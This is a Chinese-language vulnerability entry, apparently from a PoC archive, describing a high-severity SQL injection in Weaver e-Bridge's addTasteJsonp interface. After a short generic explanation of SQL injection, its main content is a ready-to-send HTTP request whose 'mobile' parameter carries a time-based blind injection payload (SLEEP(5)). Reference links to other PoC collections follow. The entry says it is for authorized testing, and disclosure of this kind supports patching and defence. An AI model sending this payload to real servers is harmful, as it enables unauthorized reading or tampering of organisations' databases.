---
title: 泛微云桥 addTasteJsonp SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 泛微
product: 泛微云桥
published: '2024-12-16'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/b8f97b86-66f7-4875-8b98-163e05ad4622
biupoc_url: https://poc.biu.life/ti/Y55QKwQbGdypMTteMNcmWihZgAlBcyjM8zTUvTr0-pt-C9kP_qpEZOzgxq7Tkmkj5t5q8pK6qvBopnExt7h5qSthpZ96
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3addTasteJsonp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1868610744943951874
- https://www.ddpoc.com/DVB-2024-8598.html
- https://cn-sec.com/archives/3649153.html
- https://cn-sec.com/archives/3624288.html
- https://github.com/laoa1573/wy876/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5%20e-Bridge%20addTaste%E6%8E%A5%E5%8F%A3SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- http://www.aqtd.com/nd.jsp?id=5568
- https://stack.chaitin.com/vuldb/detail/2a9d1227-1c02-4590-8577-1a83c9a495dd
---

# 泛微云桥 addTasteJsonp SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Y55QKwQbGdypMTteMNcmWihZgAlBcyjM8zTUvTr0-pt-C9kP_qpEZOzgxq7Tkmkj5t5q8pK6qvBopnExt7h5qSthpZ96) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：泛微云桥
- **收录日期**：2024-12-16
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /taste/addTasteJsonp?company=1&userName=1&jsonpcallback=1&mobile=1%27+AND+%28SELECT+6488+FROM+%28SELECT%28SLEEP%285%29%29%29CvMg%29+OR+%27JmLq%27%3D%27IpuI HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.84 Safari/537.36
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
```

独立文件：[`pocs/2024/2024_泛微云桥-addtastejsonp-sql注入漏洞.http`](../../pocs/2024/2024_泛微云桥-addtastejsonp-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/b8f97b86-66f7-4875-8b98-163e05ad4622
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3addTasteJsonp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1868610744943951874
- https://www.ddpoc.com/DVB-2024-8598.html
- https://cn-sec.com/archives/3649153.html
- https://cn-sec.com/archives/3624288.html
- https://github.com/laoa1573/wy876/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5%20e-Bridge%20addTaste%E6%8E%A5%E5%8F%A3SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- http://www.aqtd.com/nd.jsp?id=5568
- https://stack.chaitin.com/vuldb/detail/2a9d1227-1c02-4590-8577-1a83c9a495dd
